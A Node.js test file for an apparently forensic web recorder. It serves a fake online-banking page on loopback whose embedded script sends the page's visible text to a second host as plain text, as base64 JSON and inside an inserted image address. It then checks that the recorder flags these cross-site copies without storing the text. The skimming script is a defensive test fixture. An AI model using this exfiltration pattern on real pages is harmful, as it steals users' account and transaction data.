'use strict';
require('./safe-port'); // a random port Chromium refuses (net::ERR_UNSAFE_PORT) is asked again
// A page that sends what it shows: a script reads document.body.innerText and sends it as plain text to another site, as base64 in
// JSON before the page finished loading (matched when the load snapshot arrives), and to its own site; it also sends its title (too
// short to count) and random data (no match). The recorder matches them in memory against its own DOM snapshots; no event holds the
// page text; the model reports the other-site copies as notable. An image named in the page's own HTML whose file name is page text
// (as shops name product images after the product title) is not reported: the HTML parser loaded what the markup names. The same text
// in the address of an image a script inserts is reported, with the address's path withheld. The case verifies. Loopback only.
const assert = require('node:assert'); const { verifyCase } = require('../lib/case-verifier');
const http = require('http'); const { spawn } = require('child_process'); const fs = require('fs'); const path = require('path'); const zlib = require('zlib');
const hits = new Map(); const NL = String.fromCharCode(10);
const PARA = 'Account summary for the holder. Available balance 4,210.55 EUR. Recent transactions: Grocery store 54.20, Rent 1,250.00, Transfer to J. Doe 300.00. Your card ending 4421 is active. ';
const sink = http.createServer((q, s) => { const b = []; q.on('data', (d) => b.push(d)); q.on('end', () => { hits.set(q.url, Buffer.concat(b)); s.setHeader('access-control-allow-origin', '*'); s.end('ok'); }); });
sink.listen(0, '127.0.0.2', () => {
  const X = 'http://127.0.0.2:' + sink.address().port;
  const PAGE = ['<!doctype html><html><head><title>Online banking</title></head><body><h1>Online banking</h1><p>' + PARA.repeat(6) + '</p><img alt="" src="' + X + '/img/' + encodeURIComponent(PARA.repeat(2).slice(0, 300)).split('%20').join('+') + '.jpg">',
    '<script>',
    'function b64(t) { return btoa(unescape(encodeURIComponent(t))); }',
    "fetch('" + X + "/early', { method: 'POST', mode: 'no-cors', body: JSON.stringify({ d: b64(document.body.innerText) }) });",
    'setTimeout(function () { var t = document.body.innerText;',
    "  fetch('" + X + "/late', { method: 'POST', mode: 'no-cors', body: t });",
    "  fetch('/save', { method: 'POST', body: t });",
    "  fetch('" + X + "/title', { method: 'POST', mode: 'no-cors', body: document.title });",
    "  var r = ''; for (var i = 0; i < 3000; i++) r += String.fromCharCode(97 + Math.floor(Math.random() * 26)); fetch('" + X + "/noise', { method: 'POST', mode: 'no-cors', body: r });",
    "  var im = document.createElement('img'); im.src = '" + X + "/img2/' + encodeURIComponent(t.slice(0, 400)) + '.gif'; document.body.appendChild(im);",
    '}, 4000);',
    '</script></body></html>'].join(NL);
  const srv = http.createServer((q, s) => {
    if (q.url === '/') { s.setHeader('content-type', 'text/html'); return s.end(PAGE); }
    if (q.url === '/save') { const b = []; q.on('data', (d) => b.push(d)); q.on('end', () => { hits.set('/save', Buffer.concat(b)); s.end('ok'); }); return; }
    s.end('');
  });
  srv.listen(0, '127.0.0.1', () => {
    const env = { ...process.env, FWR_LURE: JSON.stringify({ id: 'page-text-exfil-test', url: 'http://127.0.0.1:' + srv.address().port + '/' }), FWR_LURE_NO_CLICK: '1', FWR_LURE_AFTER_TYPE_MS: '8000' };
    const root = path.join(__dirname, '..'); const bin = path.join(root, 'node_modules', 'electron', 'dist', process.platform === 'win32' ? 'electron.exe' : process.platform === 'darwin' ? 'Electron.app/Contents/MacOS/Electron' : 'electron');
    const child = spawn(bin, [path.join(root, 'tools', 'live-lure-run.js')], { env, cwd: root }); let log = ''; child.stdout.on('data', (d) => { log += d; }); child.stderr.on('data', (d) => { log += d; });
    child.on('exit', (code) => {
      srv.close(); sink.close();
      (async () => { let dir = null; try {
        assert.equal(code, 0, log.slice(-1500)); const m = log.match(/"case_id":"(CASE-[^"]+)"/); assert.ok(m, 'a case was written');
        assert.deepEqual([...hits.keys()].filter((k) => !/^[/]img2?[/]/.test(k)).sort(), ['/early', '/late', '/noise', '/save', '/title'], 'the servers got the five requests'); assert.ok([...hits.keys()].some((k) => k.startsWith('/img/')) && [...hits.keys()].some((k) => k.startsWith('/img2/')), 'both images were loaded');
        dir = path.join(root, 'test-artifacts', 'live-cases', m[1]); const text = zlib.gunzipSync(fs.readFileSync(path.join(dir, 'events.ndjson.gz'))).toString();
        const lines = text.split(NL).filter(Boolean); const ev = lines.map(JSON.parse); const byId = new Map(ev.map((e) => [e.event_id, e])); const rel = (u) => String(u || '').replace(/^[a-z]+:[/][/][^/]+/i, '');
        const found = ev.filter((e) => e.type === 'page-text-sent').map((e) => ({ path: rel((byId.get(e.ref_event_id) || {}).url), other: e.other_site, enc: e.encoding, after: Boolean(e.snapshot_after_request), chars: e.approx_chars }));
        const at = (p) => found.find((f) => f.path === p);
        assert.ok(at('/late') && at('/late').other === true && at('/late').enc === 'as written', 'plain text to the other site: ' + JSON.stringify(found));
        assert.ok(at('/early') && at('/early').other === true && /base64/.test(at('/early').enc), 'base64 sent while loading: ' + JSON.stringify(found));
        assert.ok(at('/save') && at('/save').other === false, 'its own site: ' + JSON.stringify(found));
        assert.ok(!at('/title') && !at('/noise'), 'the title and random data are not reported: ' + JSON.stringify(found));
        assert.ok(!found.some((f) => f.path.startsWith('/img/')), 'the image named in the page HTML (loaded by the parser) is not reported: ' + JSON.stringify(found));
        const img2 = ev.find((e) => e.type === 'page-text-sent' && /^[/]img2[/]/.test(rel((byId.get(e.ref_event_id) || {}).url)));
        assert.ok(img2 && img2.where === 'in the address' && img2.other_site === true && /^http:[/][/]127[.]0[.]0[.]2:[0-9]+[/][[]path withheld/.test(img2.url), 'the image a script inserted with page text in its address is reported, path withheld: ' + JSON.stringify(img2 && { where: img2.where, url: img2.url }));
        for (const l of lines.filter((x) => x.includes('"page-text-sent"'))) assert.ok(!/Available|Grocery/.test(l), 'no finding holds the page text');
        const M = require('../lib/case-model'); const obs = M.deriveObservations(M.buildCaseModel({ manifest: { case_id: m[1] }, events: ev, artifacts: [] }), ev).filter((o) => o.id === 'page-text-sent');
        assert.ok(obs.some((o) => o.weight === 'notable' && /127[.]0[.]0[.]2, a different site/.test(o.title)), 'notable observation: ' + JSON.stringify(obs.map((o) => [o.weight, o.title])));
        assert.ok(obs.some((o) => o.weight === 'info' && !/different site/.test(o.title)), 'its own site is info');
        const v = await verifyCase(dir); assert.equal(v.valid, true);
        console.log(JSON.stringify({ ok: true, test: 'page text sent, matched against DOM snapshots', findings: found }));
      } catch (e) { console.error(e); process.exitCode = 1; } finally { if (dir && !process.env.FWR_KEEP_LIVE_CASE) for (const p of [dir, dir + '.webcase.zip', dir + '.webcase.zip.sha256']) fs.rmSync(p, { recursive: true, force: true }); } })();
    });
  });
});
